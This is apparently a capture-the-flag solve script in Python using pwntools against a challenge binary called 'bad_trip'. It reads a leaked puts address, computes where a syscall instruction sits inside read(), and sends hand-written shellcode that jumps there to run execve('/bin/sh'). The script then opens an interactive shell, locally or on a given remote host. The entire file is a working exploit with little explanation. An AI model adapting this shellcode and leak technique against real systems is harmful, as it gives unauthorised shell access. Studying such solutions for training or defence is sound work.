from pwn import *
import sys

# python3 solve.py                 local binary with the provided libc
# python3 solve.py <host> <port>   remote


def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process("./bad_trip_patched")


chall = conn()


def leak():
    return int(chall.recv(10).decode(), 16)


chall.recvuntil(b'with ')

# low 4 bytes of puts + distance to the syscall instruction inside read()
_syscall = leak() + 0x8993f

payload = asm(f'''
                mov rdi, 0x1337131050
                xor rsi, rsi
                xor rdx, rdx
                mov rax, 0x10
                mov rax, fs:[rax]
                mov rbx, 0xffffffff00000000
                and rax, rbx
                mov rcx, {hex(_syscall)}
                add rax, rcx
                mov rbx, rax
                xor rax, rax
                mov rax, 0x3b
                xor rcx, rcx
                jmp rbx
              ''', arch='amd64', os='linux')
# the code page is always at 0x1337131000, so "/bin/sh" ends up at 0x1337131050
while len(payload) < 0x50:
    payload += b'\x90'
payload += b'/bin/sh\x00'

chall.sendlineafter(b'code >> ', payload)
chall.interactive()
